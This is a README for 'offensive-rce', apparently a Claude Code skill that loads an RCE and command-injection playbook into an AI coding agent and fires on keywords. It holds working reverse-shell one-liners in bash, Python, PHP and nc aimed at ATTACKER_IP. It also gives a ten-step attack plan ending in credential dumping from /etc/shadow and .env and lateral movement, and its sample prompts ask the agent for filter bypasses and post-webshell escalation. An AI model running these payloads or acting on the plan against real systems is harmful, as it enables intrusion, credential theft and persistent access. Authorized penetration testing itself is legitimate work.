<p align="center">
  <img src="https://media.cyberhawkthreatintel.com/general/1771234479938-y9566.png" alt="CyberHawk Threat Intel" width="160"/>
</p>

<h1 align="center">offensive-rce</h1>
<p align="center">
  <strong>By <a href="https://www.cyberhawkthreatintel.com">CyberHawk Threat Intel</a></strong> · Rudra Verma | Senior Cyber Security Architect
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Claude%20Code-Skill-0066cc?style=flat-square"/>
  <img src="https://img.shields.io/badge/Category-Web%20Application-red?style=flat-square"/>
  <img src="https://img.shields.io/badge/Technique-Remote%20Code%20Execution-orange?style=flat-square"/>
  <img src="https://img.shields.io/badge/License-MIT-green?style=flat-square"/>
</p>

---

## Overview

**offensive-rce** is a Claude Code skill providing a complete Remote Code Execution (RCE) and OS command injection methodology. Covers detection, blind RCE via OOB callbacks, command separators for both Linux and Windows, filter bypass techniques, reverse shell payloads in every major language, and escalation to full persistence.

> Authorized security research and penetration testing only. Unauthorized use is illegal.

---

## What This Skill Covers

| Technique | Description |
|---|---|
| OS Command Injection | Shell separator injection (;, &&, pipe, backtick, $()) |
| Blind RCE Detection | Time-based (sleep/WAITFOR) and OOB (DNS/HTTP callback) |
| Filter Bypass | Space bypass, keyword obfuscation, encoding tricks |
| Windows Injection | CMD and PowerShell specific bypass techniques |
| Reverse Shells | Bash, Python, PHP, Netcat, PowerShell one-liners |
| Shell Stabilisation | pty.spawn, stty raw, terminal fix |
| Code Injection | PHP eval, Python exec, Node.js eval, Java EL/SpEL, Ruby |
| Log4Shell (CVE-2021-44228) | JNDI injection with filter bypass variants |
| Apache Struts RCE | OGNL injection payloads |
| commix Automation | Full command reference for automated testing |
| Post-RCE Escalation | sudo -l, SUID, cron, Docker escape, cloud metadata |

---

## Installation

### Into Claude Code (global, all projects)

```bash
cp SKILL.md ~/.claude/skills/claude-red/Skills/web/offensive-rce/SKILL.md
```

### Into a specific project

```bash
mkdir -p .claude/skills/offensive-rce
cp SKILL.md .claude/skills/offensive-rce/SKILL.md
```

---

## Usage

Auto-triggers when your conversation mentions:

```
RCE · remote code execution · command injection · OS command injection
code injection · eval injection · reverse shell · blind command injection
shell injection · system() injection · exec injection · backtick injection
ping injection · curl injection · web shell · subprocess injection
```

Or explicitly:

```
Use the offensive-rce skill to test this ping endpoint for command injection
```

---

## Example Use Cases

**1. Testing a network utility:**
```
The app has a /tools/ping endpoint that takes a host parameter.
Test it for OS command injection using the offensive-rce skill.
```

**2. Blind RCE detection:**
```
I'm injecting into a report generator but get no output.
How do I confirm blind RCE with OOB callbacks?
```

**3. Filter bypass:**
```
The app blocks semicolons and spaces. What injection techniques work
with no spaces and no semicolons?
```

**4. Log4Shell testing:**
```
The app uses Log4j. Show me JNDI injection payloads including WAF bypasses.
```

**5. Reverse shell after webshell upload:**
```
I have code execution as www-data via a webshell.
Give me a stable reverse shell and show me privilege escalation paths.
```

---

## Skill Structure

```
offensive-rce/
├── SKILL.md          ← Full methodology (installed to Claude)
├── README.md         ← This file
└── examples/
    ├── command-injection-payloads.md
    ├── reverse-shells.md
    └── blind-rce-oob.md
```

---

## Methodology Phases

```
1. Map all inputs that may touch OS commands or eval functions
2. Inject time-based payload (sleep 5) → confirm delay
3. If delayed → inject OOB payload (curl/nslookup to interactsh server)
4. Confirm OOB callback → RCE confirmed
5. Execute: id, whoami, hostname, uname -a, ifconfig
6. Spawn reverse shell (bash, python, nc, powershell)
7. Stabilise shell (pty.spawn + stty raw)
8. Escalate: sudo -l, SUID, cron, docker socket
9. Dump credentials: /etc/shadow, .env, config files
10. Lateral movement to internal network
```

---

## Quick Reference: Reverse Shell One-Liners

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1

# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# PHP
php -r '$s=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# nc
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f
```

---

## Examples

See the [`examples/`](examples/) folder for:
- Command injection payload cheatsheet
- Reverse shell one-liners for every language
- Blind RCE OOB setup guide

---

## Connect with CyberHawk

<p align="center">
  <a href="https://www.cyberhawkthreatintel.com">
    <img src="https://media.cyberhawkthreatintel.com/general/1771234479938-y9566.png" alt="CyberHawk Logo" width="120"/>
  </a>
</p>

<p align="center">
  <strong>Sign up FREE → <a href="https://www.cyberhawkthreatintel.com">cyberhawkthreatintel.com</a></strong>
</p>

<p align="center">
  <a href="https://youtube.com/@cyberhawkconsultancy">YouTube @cyberhawkconsultancy</a> ·
  <a href="https://youtube.com/@cyberhawkk">YouTube @cyberhawkk</a> ·
  <a href="https://tiktok.com/@cyberhawkthreatintel">TikTok</a> ·
  <a href="https://x.com/cyberhawkintel">X @cyberhawkintel</a> ·
  <a href="https://t.me/cyberhawkthreatintel">Telegram</a>
</p>

<p align="center">
  <em>Rudra Verma | Senior Security Architect | CyberHawk Consultancy</em><br/>
  <em>Authorized security research and penetration testing only. Unauthorized use is illegal.</em>
</p>

<p align="center">
  #cyberhawkthreatintel &nbsp;#cyberhawkconsultancy &nbsp;#cyberhawkk &nbsp;#cybersecurity &nbsp;#ethicalhacking &nbsp;#pentesting &nbsp;#redteam &nbsp;#rce &nbsp;#commandinjection &nbsp;#infosec
</p>
